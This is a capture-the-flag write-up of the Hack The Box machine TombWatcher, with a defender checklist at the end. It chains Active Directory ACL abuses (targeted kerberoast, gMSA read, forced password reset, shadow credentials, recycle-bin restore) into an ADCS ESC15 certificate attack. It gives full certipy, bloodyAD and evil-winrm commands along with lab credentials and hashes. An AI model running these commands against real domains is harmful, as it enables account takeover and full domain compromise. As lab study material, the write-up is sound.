---
aliases: ["/writeups/htb-tombwatcher/"]
title: "HTB — TombWatcher"
date: 2026-11-26
side: "red"
summary: "A six-link Active Directory ACL chain — targeted kerberoast, a gMSA read, a WriteOwner, shadow credentials — leads to a user who can restore a deleted cert_admin account, and an unpatched V1 certificate template (ESC15 / CVE-2024-49019) mints an Administrator certificate."
tags: ["htb-machine", "active-directory", "adcs", "esc15", "gmsa", "shadow-credentials", "recycle-bin"]
---
**Box:** TombWatcher &nbsp;·&nbsp; **OS:** Windows (AD / `tombwatcher.htb`) &nbsp;·&nbsp; **Difficulty:** Medium &nbsp;·&nbsp; **IP:** 10.10.11.72

{{< figure src="solved.png" alt="HTB solved badge for TombWatcher" class="solved-badge" >}}

TombWatcher is an ACL-chaining marathon. Starting from one low-priv user, BloodHound maps a path that hops through six accounts using a different Active Directory primitive at each step, then finishes on **ESC15** (EKUwu / CVE-2024-49019) — arbitrary application-policy injection into a V1 certificate template on an unpatched CA.

## Recon & BloodHound

Starting creds are `henry : H3nry_987TGV!`. Collect with both RustHound-CE (for ADCS data) and bloodhound-python (for everything it still catches better), then merge:

```bash
rusthound-ce -d tombwatcher.htb -u henry -p 'H3nry_987TGV!' --zip -c All
bloodhound-python -c all -d tombwatcher.htb -u henry -p 'H3nry_987TGV!' --zip -ns 10.10.11.72
```

{{< figure src="01-bloodhound.png" alt="BloodHound overview of henry's outbound rights" caption="henry's outbound control — the start of the chain." >}}

## The ACL chain to a shell

**henry → Alfred (targeted kerberoast).** `henry` has `WriteSPN` over `Alfred`. Add an SPN, kerberoast it, and crack:

{{< figure src="02-alfred.png" alt="BloodHound edge: henry WriteSPN over Alfred" caption="WriteSPN over Alfred makes him kerberoastable." >}}

```bash
python3 targetedKerberoast.py -v -d tombwatcher.htb -u henry -p 'H3nry_987TGV!'
john --wordlist=rockyou.txt hash.txt     # Alfred : basketball
```

**Alfred → ansible_dev$ (gMSA read).** `Alfred` can add himself to the `Infrastructure` group, which is allowed to read the **gMSA** password for `ansible_dev$`:

{{< figure src="03-gmsa.png" alt="BloodHound: Infrastructure group can read the ansible_dev gMSA password" caption="Infrastructure membership unlocks the ansible_dev$ gMSA password." >}}

```bash
bloodyAD -d tombwatcher.htb -u alfred -p basketball --host dc01.tombwatcher.htb add groupMember Infrastructure alfred
netexec ldap dc01.tombwatcher.htb -u alfred -p basketball --gmsa
# Account: ansible_dev$   NTLM: bf8b11e301f7ba3fdc616e5d4fa01c30
```

**ansible_dev$ → sam (ForceChangePassword).** The gMSA can reset `sam`'s password:

{{< figure src="04-sam.png" alt="BloodHound: ansible_dev can reset sam's password" caption="ansible_dev$ can force-change sam's password." >}}

```bash
bloodyAD -d tombwatcher.htb -u 'ANSIBLE_DEV$' -p ':bf8b...1c30' --host dc01.tombwatcher.htb set password sam elbambo
```

**sam → john (WriteOwner → GenericAll → shadow credentials).** `sam` has `WriteOwner` over `john`: take ownership, grant GenericAll, then use shadow credentials (Key Credential) to recover john's hash:

{{< figure src="05-john.png" alt="BloodHound: sam WriteOwner over john" caption="WriteOwner over john → own it, then shadow-credential it." >}}

```bash
bloodyAD -d tombwatcher.htb -u sam -p elbambo --host dc01.tombwatcher.htb set owner john sam
bloodyAD -d tombwatcher.htb -u sam -p elbambo --host dc01.tombwatcher.htb add genericAll john sam
certipy-ad shadow auto -target dc01.tombwatcher.htb -u sam -p elbambo -account john
# NT hash for 'john'
evil-winrm -i dc01.tombwatcher.htb -u john -H e6b5b218141f2bddf59c4315b70ec751   # user.txt
```

## Privilege escalation — recycle bin + ADCS ESC15

`john` has `GenericAll` over the **ADCS** OU. Certipy hints at a deleted principal, and the AD **Recycle Bin** holds a removed `cert_admin` account whose `lastKnownParent` is that OU — so john can restore it and set its password:

{{< figure src="06-adcs.png" alt="The ADCS certificate template and ESC15 relationship" caption="john controls the ADCS OU — restore cert_admin, who can enroll." >}}

```powershell
Restore-ADObject -Identity 938182c3-bf0b-410a-9aaa-45c8e1a02ebf   # the RID-1111 cert_admin
Set-ADAccountPassword cert_admin -NewPassword (ConvertTo-SecureString '0xdf0xdf!' -AsPlainText -Force)
```

`cert_admin` can enroll in the `WebServer` template — a **Schema V1** template with *enrollee supplies subject*, on a CA unpatched for **CVE-2024-49019 (ESC15 / EKUwu)**. That lets an attacker inject an arbitrary application policy (here, *Certificate Request Agent*) into the issued certificate, then use it to enroll **on behalf of Administrator**:

```bash
# 1) enroll with an injected Certificate Request Agent application policy, UPN = administrator
certipy-ad req -u cert_admin -p '0xdf0xdf!' -dc-ip 10.10.11.72 -target dc01.tombwatcher.htb \
  -ca tombwatcher-CA-1 -template WebServer -upn administrator@tombwatcher.htb \
  -application-policies 'Certificate Request Agent'
# 2) use that agent cert to request a User cert on behalf of Administrator
certipy-ad req -u cert_admin -p '0xdf0xdf!' -dc-ip 10.10.11.72 -target dc01.tombwatcher.htb \
  -ca tombwatcher-CA-1 -template User -pfx administrator.pfx -on-behalf-of 'tombwatcher\Administrator'
# 3) authenticate as Administrator
certipy-ad auth -pfx administrator_*.pfx -dc-ip 10.10.11.72
# Got hash for 'administrator@tombwatcher.htb'
evil-winrm -i dc01.tombwatcher.htb -u administrator -H f61db423bebe3328d33af26741afe5fc   # root.txt
```

## What a defender should have caught

- **A chain of dangerous ACLs.** `WriteSPN`, gMSA read, `ForceChangePassword`, `WriteOwner` — individually "just delegation," together a full path to Domain Admin. Run BloodHound defensively and prune these edges; most are accidental over-delegation.
- **A gMSA readable by a low-privilege group.** `PrincipalsAllowedToReadPassword` pointing at a group an attacker can join hands out the service credential. Scope it to the hosts that actually need it.
- **A recoverable `cert_admin` in the recycle bin.** Deleted privileged accounts remain resurrectable by whoever controls their parent OU. Purge sensitive deleted objects and lock down OU control.
- **An unpatched CA with a V1 template (ESC15).** *Enrollee supplies subject* + Schema V1 + missing Nov-2024 patch = arbitrary-identity certificates. Patch CVE-2024-49019, retire V1 templates, and restrict enrollment — and alert on certificates issued with a privileged UPN or an unexpected application policy.
